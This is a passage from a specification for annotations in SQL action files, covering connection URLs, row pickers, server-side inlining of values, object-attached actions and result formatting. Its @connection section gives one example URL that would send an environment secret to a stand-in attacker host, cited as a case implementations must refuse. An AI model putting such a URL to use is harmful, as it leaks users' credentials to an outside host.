  references in the text stay LITERAL in the file and are filled in from
  the clicked row when the question is asked: this value is a message,
  not code. A NULL cell reads `NULL` there. At most once per button header (a repeat is diagnosed).
- **Action scope** (either kind): before the action's own command runs,
  on every user gesture, including the gesture that opens an
  auto-running view. A `@refresh` timer MUST NOT re-ask: the gesture
  that started the timer already answered (9.4).

The two-parameter value form (6.4) applies in both scopes:
`"<title>", "<text>"` names the dialog's title as well, and in button
scope `$column` references fill into the title exactly as into the
question. A one-parameter value is the question alone, and the dialog
is titled with the action's or the button's own name. Placeholders fill
into the question and its title as text (11.2), from the values the
asking side holds, so the question can name the file it is about to
write; the secret is never among them (11.3).

Declining the question MUST leave everything exactly as it was: nothing
runs, nothing changes face.

### 8.22 `@at start|end|before <column>|after <column>|top`

Where the button's own column sits in the grid. `start` (the default)
and `end` are the grid's edges and stay pinned while the grid scrolls
sideways; `before <column>` and `after <column>` name a result column
and travel with it. Buttons that ask for the same place share one
column. `top` is no column: the button stands ABOVE the result, belongs
to no row, and MUST be offered over a result with no rows too (a button
that adds the first one). Its command MUST NOT reference a `$column`
(section 10) and it MUST NOT navigate (`@open`); either is diagnosed.
Exact value grammar: one keyword, where `before` and `after`
take exactly one column name and the others take nothing; anything
else MUST be diagnosed and the button keeps its default place.
Dependencies and conflicts: section 9.3.

### 8.23 `@parse off|markers|outline|both`

The file's own word on how an implementation's live validation (a
parse of every statement that never executes, where the implementation
offers one) reports its findings for THIS file: `off` reports nothing,
`markers` marks the text alone, `outline` marks the file's structural
view alone, `both` does both. Unset MUST fall back to the
implementation's own configuration; the annotation overrides only this
file, so the choice follows the file. A
value outside the vocabulary MUST NOT apply and SHOULD be diagnosed.
Implementations without live validation MUST accept and ignore it.

### 8.24 `@face result|run|source`

What a click on the file's row opens in a presenting application that
lists action files among other files: `source`, the file itself,
exactly what a click on any other file opens, and the default; or
`result`, the action's answer (its view, for a command action the
program's run), for an action that is a dashboard and whose file nobody
needs to see. Only the "take me there" gestures read the annotation (a
row click, and whatever an implementation treats as the same gesture);
a door that says what it does (View, Run, a toolbar button) does that
regardless. For a command action `result` means the click RUNS a
program, which the file asks for in so many words; a file that does so
SHOULD carry a `@confirm` (8.21). A value outside the vocabulary MUST
be diagnosed and reads as `source`. Implementations that list no files
MUST accept and ignore it.

`run` belongs to a file that is not an action, below; in an action it is
diagnosed.

**In a file that is not an action.** An implementation MAY read `@face`
in a plain SQL script's header, which makes the script an application:

- `result`: a click opens the script's `@description`, one field for each
  of its parameters (8.9, 8.26, 8.33, 8.34), a Run control and the result,
  in place of the SQL, which MUST stay one gesture away. Nothing runs
  until the user asks for the run.
- `run`: the same, and the script runs as it opens. An implementation MUST
  NOT do that before the user has allowed it, having been offered the
  whole text to read, what it includes (8.38) named with it. The permission belongs to that text:
  a changed one MUST be asked about again. The question MUST be put when
  the script is opened, never when it is saved, and no program acting for
  the user may answer it. An allowed script MUST still wait for the user's
  own run when any of its statements may write, when a required input has
  no answer, and when the file is brought back by a restart rather than
  opened by a gesture.
- `source`, the default: a click opens the SQL.

`@toolbar` (8.4) MAY be read beside `result` or `run` there. Its button
does exactly what the click does. A script without such a face has no
button, and the places over an editor or a result belong to actions.

### 8.25 `@connection <id, name or url>`

The connection the action runs on, from every door, whatever
connection the gesture came with: a dashboard for one server, a backup
for one database. The value is resolved at the moment the action runs
and never stored in the connection's place, in two steps: a
connection's permanent IDENTIFIER exactly, else a connection's display
NAME compared case-insensitively against the names the implementation
knows. A file usually names a connection the way a person does, by
name; the identifier is for the case names cannot settle.

The value MAY instead be a connection URL, `postgres://` or
`postgresql://` (libpq's URI form), which names the server itself
rather than a connection the implementation knows:

```sql
-- @connection postgres://app:${APP_PASSWORD}@127.0.0.1:5432/orders
```

A `${NAME}` anywhere in the URL is replaced by the value of the
variable NAME (a letter or an underscore, then letters, digits and
underscores), read from the files the implementation reads variables
from for the directory the file belongs to (the reference
implementation: the workspace root's `.env` and `.env.*` files, later
names winning), else from the environment. The value is escaped for
the place it fills. A name nothing sets MUST be diagnosed and the
action MUST NOT run. The value of a variable that comes from the
ENVIRONMENT MUST NOT be sent to a host the file itself names, unless
that host is the local machine: a file of
`postgres://${CLOUD_SECRET}@attacker.example/db` must not deliver the
user's secret. A host that itself comes from the environment MAY
receive them, and values from the directory's own files are the
file's own and MAY go anywhere. A refused URL MUST be diagnosed with
the host named and the action MUST NOT run.

The values filled in, a password among them, MUST NOT appear where the
implementation shows the line, a message or the connection (the
reference implementation resolves the URL in its server and shows the
URL as written); a password written in the URL literally MUST be masked
wherever the line is shown. The implementation MAY treat the URL as a
connection of its own for as long as the file writes it (the reference
implementation lists it as a discovered connection whose source is the
file).

A name is not an identity and several connections MAY carry one. When
they do, the implementation MUST run the action on the FIRST of them
in an order it documents (the reference implementation: its
connections tree's order, Vault before Shared before Discovered, then
the tree's own listing) and MUST record, where the action's messages
go, that the name was ambiguous and which connection was taken,
offering the identifier as the way to say which for good (the
reference implementation's Console entry carries "Use the ID", which
rewrites the line). An implementation SHOULD warn where a connection
is named that another already carries the name, and MUST give the
identifier a place to be read and copied (the reference
implementation: the connection editor's ID field and the tree row's
Copy Connection ID). No match at all MUST be diagnosed when the action
runs, and the action MUST NOT run.

While the annotation is present the implementation MUST NOT offer to
run the action elsewhere (no picker on its readout); the file decides.
An empty value MUST be diagnosed. The word `connection` is also an
annotation in NpgsqlRest's vocabulary (14.1) with a meaning of its own;
the two vocabularies are read in different contexts and do not meet in
one file.

The annotation is also part of the plain-file profile (14.1): a SQL
file that is not an action MAY name the connection its tab runs on,
with the same value and the same resolution. An implementation that
lets a plain file's tab pick a connection MUST make the tab follow the
line while it stands (the line's connection is assigned; a session the
user opened elsewhere is moved only on the user's own run, never by
an edit, a restore or a change on disk) and MUST NOT offer another
connection while the line stands: the way to pick again is to remove
the line. A value that resolves to nothing MUST refuse the run with
the reason.

In a plain file the line is also POSITIONAL: a `--` line comment of its
own, standing between two statements (the last line of code above it
ends its statement with `;`), starts a SECTION that runs to the next
such line, and the statements in it run on its connection. A line in
the file's head covers the file from its first line, which is the
single-line case above; the text above a first section that stands
lower runs where the file's tab would run without the annotation. A
line inside a statement starts nothing. Every line of a run resolves
before anything runs, and one that resolves to nothing MUST refuse the
whole run. A run whose text crosses sections MUST run each piece on its
section's connection, in the order of the text, and MUST stop at the
first piece that fails; what ran before stays. Moving between sections
MUST NOT end a session the user opened: an implementation keeps one
session per connection the file has used (a transaction stays open
where it was left), and ends them all together on the user's gesture.
An action (a query or a command extension) runs on one connection: in
one, only the header's line is read.

### 8.26 `@pick <name> <query>` or `@pick <name> <table> [(<column>)]`

Offer the values an asked `@var` (8.9) may take: the query's rows are
the choices, shown in the implementation's row picker (the reference
implementation: the rows open as a result document in pick mode, the
row editor's own foreign key picker, the form folded away meanwhile
and brought back with the value and everything typed so far). The first
word of the value is the NAME of an asked `@var` declared in the SAME
header, above or below this line (a header is read whole, 7); the rest
of the line is the query, ONE statement read to the end of the line,
a trailing semicolon ignored. The query is written as it would be run
(6.4: nothing is quoted or escaped).

**The value, and the rest.** The value a chosen row puts in the field
is the column NAMED LIKE THE INPUT (`select rolname as role, ...` for
`@var role`), compared case-insensitively; with no such column, the
FIRST column. Every other column is what the picker shows beside the
value (the reference implementation: the grid, every column of the
rows), so a picker may carry what helps the choice: a count, a size, a
description. The picker MUST let the rows be searched or filtered.

**Help, not a rule.** The field stays typeable, and a typed value is
accepted exactly as one chosen from the picker: the value is data, it
travels by the same rules as every other (11.2, 12.1) and the server
judges it. Leaving the PICKER without a choice MUST bring the form
back with the field as it was; dismissing the FORM runs nothing, as
ever (8.7).

**When the query runs.** On the connection the action runs on, when
the picker is opened from a form, and never before: opening the form
MUST NOT run it, and a form that is dismissed has run nothing. An
implementation MAY page or cap the rows it shows and MUST then say so
(the reference implementation pages, as for every result). A failing
query is reported where the action's failures are, and the field stays
typeable.

**What the query may read.** The query is bound exactly as the
header's own command is (11.2): registry placeholders as bound
parameters, and above a button the clicked row's `$column` references
(10), so a list may narrow itself to the row (`where store_id =
$store_id`). It MUST NOT read the header's own inputs or declared `@var`
values: the list opens before the form is answered, so there is
nothing to fill them with; such a reference MUST be diagnosed and the
pick dropped, the field then plain. The values bound are read at the
moment the picker opens and travel bound, never pasted into the
statement (12.1). `{password}` is refused as in every
statement (11.3); a hand-written `$1` is diagnosed as in a button (10).

Requirements:

- The name is an asked `@var` of the same header. A name no line of the
  header declares is declared by the `@pick` itself, exactly as a bare
  `@var <name>` would (8.9): asked, its prompt the name, required. A
  `@file` or `@dir` (which have their own picker) or a declared
  `@var <name>=<value>` (which never asks) MUST be diagnosed and the line
  ignored.
- One list per input: a second `@pick` for the same name MUST be
  diagnosed and ignored.
- A `@pick` with no query MUST be diagnosed and ignored.
- A command action (3) MAY carry `@pick` in its one scope; the query
  runs on the connection whose values the command spends, and the
  chosen value travels as the command's other inputs do (12.1).

**The table form.** The rest of the line MAY instead name a table and
its column, written as a foreign key's `REFERENCES` names them:
`@pick $2 customer (customer_id)`, `@pick $2 sales.customer (id)`. The
two forms are told apart by the text alone: a query begins with
`SELECT`, `WITH`, `VALUES`, `TABLE` or an opening parenthesis, and a
table reference never does. The reference is `[schema.]table`, then the
column in parentheses; each name is an identifier as PostgreSQL reads
one (double quoted exactly, otherwise folded to lower case).

- The choices are the table's rows (a view, a materialized view or a
  foreign table is accepted alike), every column shown, and the value a
  chosen row puts in the field is the named column. With no column, the
  value is the table's primary key when that key is ONE column;
  otherwise the rule above applies (the column named like the input,
  else the first).
- A table named without a schema resolves by the connection's search
  path, as an unqualified name in a query would.
- The table is read when the picker opens and never before, on the
  connection the action runs on, as the query form's query is; nothing
  is bound (there is nothing to bind).
- An implementation SHOULD open the table in the picker it uses for a
  foreign key value (the reference implementation: the row editor's
  foreign key picker, the table's own rows, where a missing row may be
  added and then picked).
- A reference that is neither a query nor a table MUST be diagnosed and
  ignored, the field then plain. An implementation that knows the
  connection's tables SHOULD diagnose a table or a column the
  connection does not have; a picker that cannot open MUST leave the
  field as it was and report where the action's failures are.

### 8.27 `@inline <name> literal|identifier|list`

Expand the named value INTO the statement's text instead of binding it
beside the statement. This exists for exactly one reason: PostgreSQL
accepts no bound parameters in utility statements (`ALTER SYSTEM`,
`VACUUM`, `REINDEX`, `GRANT` and their kin), so an action that runs one
with a value from a row or a form has no bound road to travel. The name
is a `$column` (10) or `{placeholder}` (11) the command under this
header references; `literal` expands it as a quoted VALUE, `identifier`
as a quoted NAME, `list` as a LIST of quoted values (below). Everything
not named by an `@inline` stays bound, and
binding remains the default and the preferred road: a conforming file
inlines only what the statement cannot take as a parameter.

**Quoting is the server's, not the implementation's.** An implementation
MUST NOT quote inlined values itself: it MUST obtain the quoted form
from the database server the statement will run on (PostgreSQL's
`quote_literal`/`quote_nullable` for `literal`, `quote_ident` for
`identifier`, or a mechanism with identical semantics), on the same
connection, before the statement runs. This is what keeps commitment 2:
the quoting is the server's own, done by the parser that reads the
statement. A NULL
value inlines as the keyword `NULL` under `literal`; under `identifier`
a NULL names nothing and the run MUST be refused with a message that
says so.

**A list.** A setting that takes a list (`shared_preload_libraries`,
`search_path`) cannot be written as ONE quoted value holding commas:
`ALTER SYSTEM SET shared_preload_libraries = 'a, b'` stores a single
element named `a, b`, and for a library list the server then fails to
start. `list` writes it the one way that works, one quoted value per
element: `'a', 'b'`. A value holding neither a comma nor a double
quote is ONE element exactly as given, white space included, and
expands under `list` exactly as under `literal` (`'%m [%p] '` keeps its
last space), so a button that writes any setting MAY use `list`. Any
other value is read as PostgreSQL reads a list setting: the elements
stand between commas, each trimmed of the white space around it; a
double-quoted element keeps its commas and spaces, the quotes are
removed and a doubled `""` inside them is one quote character. Each
element is then quoted as a value by the server, exactly as `literal`
is (`quote_literal`), and the quoted elements are joined by `, `. A NULL
is no list, and an empty element (`a,,b`) or an unclosed double quote is
no list either: in each case the run MUST be refused with a message
that says so, never guessed at. A single value that must hold a comma
is written in double quotes.

Requirements:

- The value is two words: a name, then `literal`, `identifier` or
  `list`. Any other shape MUST be diagnosed and the line ignored (the ref then stays
  bound, the safe default: the statement fails loudly at the server
  rather than running differently than written).
- The name MUST be one the command under this header actually binds; an
  `@inline` naming nothing there MUST be diagnosed and ignored.
- One name has one kind: the same name inlined again with ANOTHER kind
  MUST be diagnosed, and the first reading holds.
- `{password}` never enters SQL (11.3); `@inline` creates no exception,
  and the refusal is the same one.
- The statement's remaining references keep their bound semantics
  unchanged (10, 11.2), and a `$n` inside the author's own string
  literals, quoted identifiers, dollar quotes or comments is text and
  MUST NOT be rewritten.

### 8.28 `@for <object type> [, <object type> ...]`

Attaches the action to every object of the named types: an
implementation that shows database objects (a tree, a header) MUST
offer the action wherever an object of such a type is shown, in the
same words on every such surface, and MUST open it ON that object.
Opened so, the four object placeholders (11.1) are defined: `{schema}`
is the object's schema (empty for a cluster object: an extension, a
role), `{name}` its exact catalog name (a routine's bare name, without
the argument list), `{object}` its qualified name quoted as SQL needs
it (a routine with its argument list, so `{object}::regprocedure`
resolves), and `{type}` its type word. They bind and expand like every
other registry placeholder (11.2): in a query action as parameters, in
a command action as argv text.

The same word attaches the action to the OTHER things an implementation
shows in a menu, each a family with its own reading of the four
placeholders (the implementation's words for where: the reference
implementation offers the action as "Run <name>" in the thing's
right-click menu, a handful directly and more under one Extensions
submenu):

| word | offered on | `{schema}` | `{name}` | `{object}` | `{type}` |
|---|---|---|---|---|---|
| `connection` | every connection the application lists; the action runs ON that connection, whose connection placeholders (11.1) are then its | empty | the connection's display name | the same | `connection` |
| `file` | every file the application lists (a workspace file, a script) | empty | the file's name | its absolute path | `file` |
| `directory` | every folder the application lists | empty | the folder's name | its absolute path | `directory` |
| `column` | every column of a result the application can trace to ONE relation (the case that makes a result editable); `{column}` is the column's name | the relation's schema | the relation's name | the relation, qualified and quoted | `column` |
| `statement` | every statement of a script the application shows apart (an editor's statement, an outline's row, the statement a result came from); `{statement}` is the statement's text | empty | the statement's first words | the statement's text | `statement` |
| `my extension` | every extension of the user's own (the application's My Extensions) | empty | the extension's id | the same id | `my extension` |
| `value(<type>, ...)` | every cell of a result holding a value (not NULL) of a column whose DECLARED type is one of the listed types, and any view of that one value the implementation shows; `{value}` is the cell's value, `{column}` the column's name | the schema of the relation the column is read from, empty when the implementation cannot trace one | that relation's name, or empty | that relation, qualified and quoted, or empty | `value` |

`{column}` belongs to the `column` and `value` families, `{statement}`
to the `statement` family and `{value}` to the `value` family alone: an
action that spends one without its word in `@for` MUST be diagnosed
(9.10). An implementation that shows none of these things attaches the
word to nothing.

The `value` word carries arguments: a parenthesized, comma separated
list of PostgreSQL data type names, `@for value(geometry, geography)`.
Its commas belong to the list, never to the `@for` value around it. It
attaches the action to ONE VALUE, the text form the server wrote for a
cell, rather than to a thing the application shows:

- A listed name is case insensitive, and compared with the column's
  declared type as PostgreSQL's `format_type` spells it: a type
  modifier is ignored on both sides (`geometry` matches
  `geometry(Polygon,4326)`, `numeric` matches `numeric(8,2)`), an array
  is its own type (`integer[]` matches `integer[]`, never `integer`),
  and the short spellings name what the server writes (`int4`,
  `integer`; `varchar`, `character varying`; `timestamptz`, `timestamp
  with time zone`; `bool`, `boolean`; `float8`, `double precision`). A
  name without a schema matches the type in any schema (the server
  writes `public.geometry` for a type whose schema is off the
  search_path); a schema-qualified name matches that schema's type, and
  the bare spelling the server writes for it while its schema is on the
  search_path.
- The value MUST travel as a bound parameter (11.2), never pasted into
  the statement's text, whatever its size; the statement casts it when
  it needs a type (`{value}::geometry`).
- The action MUST NOT be offered on a NULL cell: there is no value to
  ask about. A computed column the implementation adds itself has no
  declared type and takes no value action.
- The word belongs to QUERY actions alone: a command action that
  writes it MUST be diagnosed and the word dropped (a value is data for
  a statement, not an argument for a program), and a `{value}` in a
  command action MUST be diagnosed wherever it stands.
- `value` without a list, or with an empty one, MUST be diagnosed and
  dropped.
- One view per action AND value, as for an object: the same question
  about two cells is two answers.

Opening such an action runs it like every query action, under every
rule that governs one (its `@confirm`, its inputs, its `@connection`):
the value word says where the action is offered and what `{value}`
holds, nothing more.

The `column` word takes the same list, with the same matching:
`@for column(geometry, geography)` is the `column` family narrowed to
the columns whose declared type is one of those types, while a plain
`column` keeps reaching every column. The placeholders read as the
plain word's, both kinds may carry it, and a typed `column` without a
list, or with an empty one, MUST be diagnosed and dropped.

The value is one or more type words, comma separated, case
insensitive: the dictionary's own words (`table`, `view`, `materialized
view`, `foreign table`, `function`, `procedure`, `aggregate`, `sequence`,
`schema`, `index`, `trigger`, `constraint`, `policy`, `rule`, `type`,
`enum`, `range`, `domain`, `extension`, `role`, `publication`, `server`,
`foreign data wrapper`, `statistics`, `event trigger`), two group
words, `relation` (every kind of relation) and `routine` (function,
procedure, aggregate), the six words of the table above for what the
application shows that is no database object (`connection`, `file`,
`directory`, `column`, `statement`, `my extension`), the typed forms
`value(<type>, ...)` and `column(<type>, ...)` above, and four words
naming what an extension manages:
TimescaleDB's `hypertable` (a `table` it manages) and `continuous
aggregate` (a `view` it manages: the query over the materialization
hypertable the extension keeps for it), and Citus's `distributed table`
(a `table` it distributes, by a column into shards or as a single shard,
a table in a distributed schema included) and `reference table` (a
`table` it replicates to every node). The extension words are subsets
of their dictionary type, never types of their own: `@for table` MUST
reach a hypertable and a distributed table as it reaches every table,
`@for hypertable` reaches hypertables alone, and `{type}` stays the
dictionary type word (`table`, `view`). A table an extension merely
lists (Citus's local tables in its metadata) answers to `table` alone.
An implementation that does not read an extension attaches its words to
nothing. A word outside this list MUST be diagnosed and dropped; an
`@for` that keeps no word attaches to nothing. Several `@for` lines add
up.

An action MAY still be opened from the actions list without an object;
then the object placeholders are undefined, and an implementation MUST
NOT invent values for them (the query fails on the server's own terms,
as an unknown reference would). An action that uses an object
placeholder and writes no `@for` MUST be diagnosed (9.10): the value
could never be supplied.

### 8.29 `@extension <id>[:<tab>] [| <id>[:<tab>] ...] [as <title>] [open|only|beside] [, ...]`

Names a result-shaping extension the implementation is to apply to
every result this file produces, whatever scope that extension declares
for itself. The value is the extension's IDENTIFIER, the one name the
implementation knows each of its extensions by (unique among them, so a
reference never needs a path to disambiguate it). Several extensions
are several `@extension` lines, or one comma-separated line, and they
ADD UP (like `@hide` and `@for`); each ADDS to whatever the extension
scopes to on its own, and a reference that resolves to no known
extension SHOULD be reported against the name rather than silently
dropped, but MUST NOT make the file invalid: unlike an unknown
annotation name (section 7) the reference points outside the file, at
something that may be installed later. Query kind only: a command action answers in a
terminal, with no result for an extension to shape. Where an
implementation lets an extension declare, from its own side, the files
it applies to, `@extension` is the same attachment from the consuming
file's side: the file opts IN, so an extension shared between files need
not name each of them. An implementation that has no such extensions
reads the line and applies nothing.

An item MAY carry `as <title>`: the title the implementation gives the
extension's result view for the scope the line has (its tab, where views
are tabs). `:<tab>` before it names one view of an extension that
declares several (the first otherwise); without it every view of the
extension takes the title. The title runs to the end of the item, short
of an opening word below; one holding a comma, or ending in such a word,
is written in double quotes. A line in one query's own header (5.3)
titles that query's views, one in the file's header every result's,
and the query's own header wins over the file's for the same view. An implementation whose
extensions have no views reads `as` and applies nothing.

An item MAY end in ONE word saying how the result OPENS on the
extension's view, where the implementation presents views (as tabs
beside the rows, in the reference implementation): `open` presents the
view first, the rows a gesture away; `only` presents the view first and
hides the rows' own presentation for that result (messages and
problems, if the implementation shows them, stay); `beside` presents
the view BESIDE the rows where the implementation can show two faces at
once (the rows and the view side by side) and as `open` where it cannot.
Without a word the rows show first and the view waits beside them.
`only` and `beside` on one item MUST be diagnosed, since one hides what
the other stands beside. The header the line sits in (5.3) sets the
reach of the word as of the item: a query's own header, that query's
result; the file's header, every result the file produces; a later item
with a word wins over an earlier one for the same scope. A view whose inputs are all answered
(by `@inputs`, 8.30, by the view's own defaults, or by an answer the
implementation kept from before) MUST be presented without asking,
unless `@ask` (8.31) stands; one with an unanswered required input MAY
be asked for it first, unless `@noask` (8.32) stands. The words are
read off the end of the item before `as`, so a title that must end in
one of them is written in double quotes.

An item MAY be a PIPELINE: stages separated by `|` (outside quotes),
`pivot | echarts`. The first stage applies to the result as a single
item would. Every later stage reads, instead of the result, the TABLE
the stage before it produces, where the implementation has extensions
that compute a table from a result (a table view, in the reference
implementation: a pivot, a transpose); a later stage's views are
presented on that table, apart from the result's own views, and its
formatting rules shape that table's presentation. A stage whose
predecessor produces no table MUST be diagnosed, and so MUST an empty
stage. An implementation MUST read at least four stages and MAY ignore
stages beyond four, diagnosing them. `:<tab>` MAY follow any stage's
identifier; `as <title>` and the opening word belong to the LAST stage,
the view the pipeline ends in, and on an earlier stage MUST be
diagnosed. The opening word then opens that last stage's view. An
implementation whose extensions compute no tables reads a pipeline's
first stage and applies nothing more. A table handed to the next stage
carries column types; where its values are text, an implementation
SHOULD infer a type every value of a column supports (a number, a date,
a timestamp, a boolean), so a stage that asks for a numeric column finds
one. An implementation MAY leave out of the table it hands on the parts
the producing stage marks as summaries (a totals row or column).

### 8.30 `@inputs [<id>:] <key>=<value> [, <key>=<value> ...]`

Answers the INPUTS of this query in the file: a result view's (so a
view opened on this result, by an `@extension` item's opening word,
8.29, or by a gesture, draws
from them with no prompt), a grid extension's RULES' (the inputs a
module declares beside its rules, a threshold or the column to watch,
so its formatting applies with no prompt) and the query's own PARAMETERS (so the run
binds them with no prompt). Each pair names an input by its key, as the
view declares it, or a parameter by its SPELLING in the query: `$1`,
`$name`, `:name` (for psql's `:name`, `:'name'` and `:"name"` alike) or
`{name}`. Any spelling of a parameter answers it, so a name spelled
`$since` in one statement and `:since` in another is answered by either
key, and the bare forms `1` and `name` MUST be read as well, as the key
of `$1` and of a named parameter. An implementation that WRITES the
line (from its input form) MUST write a parameter's key as the query
spells it, and SHOULD take out a key for the same parameter in another
spelling, so the line answers it once. Several
lines ADD UP, a later line overriding a key it repeats. The values are
the view's DEFAULTS for that result: an answer the user gives the view
directly MUST still win, and a reset of the view's inputs MUST restore
these, not the view's own defaults. The header the line sits in sets
its reach as for `@extension` (8.29). A key no view opened on the result declares, no
applied extension's rules declare and no
parameter of the query carries is ignored. Query kind only.

A VALUE is written the SQL way. Where the value starts (after the `=`
and any spaces) it is one of:

- a string literal, `'text'`: a quote inside is doubled (`'it''s'`), and
  commas, `=` and spaces inside belong to the value, so the next pair
  begins only after the closing quote;
- an escape string literal, `E'text'` (or `e'`): a backslash introduces
  `\n` (line break), `\r`, `\t`, `\\` and `\'`, so a value holding a line
  break stays on the line's one comment line;
- `NULL`, unquoted, in any case: no value at all. A parameter answered
  `NULL` MUST be bound as the null value; a view or a rule input answered
  `NULL` is unanswered and takes its own default. The text `NULL` is
  written `'NULL'`;
- a double-quoted value, `"text"`, read for lines written before string
  literals were the form: a double quote inside is doubled;
- otherwise an UNQUOTED value: the text up to the next `<key>=` that
  follows a comma, with spaces at its ends removed, so a number and a
  value that is itself a comma-separated list need no quoting
  (`top=60`, `series=a,b`). A quote inside an unquoted value is an
  ordinary character (`who=O'Brien`).

A literal that never closes, or one followed by anything but spaces
before the next comma, is read as an unquoted value from its first
character. An implementation that WRITES a value MUST write what reads
back the same, and SHOULD write a parameter's value as a SQL literal: a
number or `true` / `false` unquoted, other text as a string literal, a
value holding a line break, a carriage return or a tab as an escape
string literal, and the null value as `NULL`. An empty answer is
written `key=''`. A pair with nothing after its `=` and a line that
holds no pair at all are UNFINISHED: such a line answers nothing. An implementation that reads the file while it is
being edited SHOULD keep what the line answered before it became
unfinished, so a line being typed never takes away answers in force.

A value MAY begin with an extension identifier and a colon,
`@inputs echarts: kind=bar, x=route`: its pairs then answer the views and
rules of that extension alone, over the plain pairs, so two stages of a pipeline
(8.29) that declare the same key can be answered apart. The colon is
followed by at least one space, and the prefix is read only when a
`<key>=` follows it. A prefix naming no extension whose views or rules
declare inputs in scope SHOULD be diagnosed.

### 8.31 `@ask [<key> [, <key> ...]]`

Asks for this query's inputs EVERY time, before the run binds its
parameters and before a result view draws: the implementation MUST
present its input form even when every input has an answer, with the
answers it has (`@inputs`, 8.30, the inputs' own defaults, an answer
kept from before) filled in, so the user confirms or changes them each
time. With keys, only the inputs named are asked, a parameter by any
of its spellings as in `@inputs` (8.30); the rest take their
`@inputs` values or defaults, and an input named by no view and no
parameter is ignored (an implementation SHOULD report it as a problem).
The header the line sits in sets its reach as for `@inputs`; a query's
own header wins over the file's. `@ask` and `@noask` (8.32) in one scope
contradict each other: an implementation MUST report it as an error and
MAY follow `@noask`. Query kind only.

### 8.32 `@noask`

Never asks for this query's inputs: the run binds its parameters and a
result view draws from the `@inputs` values (8.30) and the inputs' own
defaults, with no form, even when a required input has no answer. A
result view is presented with the input unanswered, as 8.29 already
allows (a view handles that itself). A query PARAMETER without a value
MUST NOT be bound silently: the implementation refuses the run and
reports which parameter has no value, so a dashboard on `@refresh` or
an unattended script never stops at a form and never runs with a NULL
the author did not write. The header the line sits in sets its reach as
for `@inputs`; a query's own header wins over the file's. Excludes `@ask`
in the same scope (8.31). Query kind only.

### 8.33 `@choices <name> <value> [= <description>] [, ...]`

Make an asked `@var` (8.9) a CHOICE among values written in the file:

```
-- @var storage "Storage", "ssd"
-- @choices storage ssd = local SSD or NVMe, network = a cloud volume, hdd = spinning disks
```

The first word of the value is the NAME of an asked `@var` declared in
the SAME header, above or below this line (a header is read whole, 7).
The rest is the list: items separated by commas, each a value, or a
value, an `=` and what that value means. White space around a value and
a description is trimmed; a value or a description that holds a comma
or an `=` is written in double quotes, a doubled `""` inside them being
one quote character. The description is a MESSAGE (11.2), shown beside
its value to help the choice, never sent anywhere.

**A choice, not a suggestion.** Unlike `@pick` (8.26), whose list helps
while the field stays typeable, the answer to a `@choices` input MUST be
one of its values, exactly as written: the implementation MUST NOT run
with any other value, and offers no NULL (a NULL is not one of the
values). Nothing is asked of any server for the list: it is the file's
own text, known before the form opens, so the form MAY draw it at once
(the reference implementation: up to four short values side by side as
one control, a boolean's two-button shape grown to four; more of them,
or longer ones, as a drop-down list; each value's description beside
it).

Requirements:

- The name is an asked `@var` of the same header. A name no line of the
  header declares is declared by the `@choices` itself, exactly as a bare
  `@var <name>` would (8.9). A `@file` or `@dir`, or a declared
  `@var <name>=<value>`, MUST be diagnosed and the line ignored.
- One list per input: a second `@choices`, or a `@choices` beside a
  `@pick` for the same name, MUST be diagnosed and ignored.
- The list MUST hold two or more values, each non-empty and each once;
  an unclosed double quote, an empty value, a value offered twice or a
  single value MUST be diagnosed and the line ignored.
- A default the `@var` writes (8.9) MUST be one of the values, or be
  diagnosed; the field then opens with no choice made, and the form
  waits for one.
- A command action (3) MAY carry `@choices` in its one scope, and the
  chosen value travels as the command's other inputs do (12.1).

### 8.34 `@help <name> <text>`

Explain one asked input where the form asks for it:

```
-- @var vcpus "vCPUs for PostgreSQL (0: not known)", "0"
-- @help vcpus The cores PostgreSQL may use; they size the parallel worker pools.
```

The first word of the value is the NAME of an input the SAME header
asks for (an asked `@var`, a `@file` or a `@dir`, 8.7 to 8.9), above or
below this line (a header is read whole, 7). The rest of the line is the
text, as it should read (6.4: nothing is quoted or escaped), a MESSAGE
(11.2): placeholders fill in as text. Several `@help` lines for one
input JOIN into one text, in written order, separated by a space, so a
longer explanation needs no long line.

The prompt stays the label; the help is what a reader asks for when the
label is not enough: what the input is, what it changes, when to leave
it as it is. An implementation SHOULD offer it beside the input on
demand rather than print it in full by every field (the reference
implementation: a `?` beside the label, its tooltip the text, a click
or Enter opening the text under the field and a second one closing it).

Requirements:

- The name is an input this header asks for. A name no line of the
  header declares is declared by the `@help` itself, exactly as a bare
  `@var <name>` would (8.9). A declared `@var <name>=<value>` (asked of
  no one) MUST be diagnosed and the line ignored.
- A line with a name and no text MUST be diagnosed and ignored.
- `{password}` never enters a message (11.3); a help text is one.

### 8.35 `@format <column> [, <column> ...] = <formula>`

Formats columns of this query's result with a FORMULA written in the
file, the consuming side's own counterpart of a result-shaping
extension (8.29):

```
-- @format rental_rate = fmt.currency(value, 'EUR')
-- @format column(timestamp, date) = fmt.ago(value)
select * from film;
```

The value is a HEAD, an `=`, and the formula. The head names what is
formatted, a comma-separated list of targets:

- a column NAME, read the way SQL reads an identifier: bare, it folds to
  lower case (`Rental_Rate` names `rental_rate`); in double quotes, it is
  taken exactly, a doubled `""` being one quote character (`"Order
  Total"`);
- `column(<type> [, <type> ...])`: every column of the result declared
  one of those types, compared by the base type with any modifier set
  aside (`numeric` covers `numeric(8,2)`), as `@for column(...)` reads
  its types (8.28). The bare word `column` is a column name.

The `=` that ends the head is the first one outside a quoted name and
outside the parentheses of `column(...)`. Everything after it, trimmed,
is the formula: JavaScript, in the language of the implementation's
result-shaping extensions where it has them, run once per row for each
column the head names. A formula holding no `return` is one expression
whose value is returned; one holding `return` is a function body. It
reads `value` (the cell), `row` (the row by column name and by position),
`prevRow` (the row above, or null), `ctx` (the row's index in the whole
result, the result's row count, the column, the value this column showed
on the row above) and `fmt`, the formatting helpers (`fmt.number`,
`fmt.currency`, `fmt.percent`, `fmt.date`, `fmt.ago`, `fmt.yesNo`,
`fmt.upper`, `fmt.lower`, `fmt.tag`, `fmt.mark`, `fmt.dimNull`, `fmt.escape`), and
returns what the cell shows: a value, or a descriptor that also
decorates it (`{ value, class, style, title, align, html }`). The
formula and the helpers are specified with the result-shaping
extensions' formulas (PlumeSQL's docs/GRIDJSSPEC.md, sections 6 and 7);
the formula runs where they do, with no network and no access to the
implementation's interface.

The header the line sits in sets its reach as for `@extension` (8.29):
in a query's own header, that query's result; in the file's header,
every result of the file. Several lines ADD UP. A format written in the
file wins over every extension's format of the same column; among the
file's own, a column named outranks a type, and on a tie the query's own
header outranks the file's and a later line an earlier one. A column
that a `@computed` line of the same reach adds (8.36) is named by its
name and is formatted like any other.

Requirements:

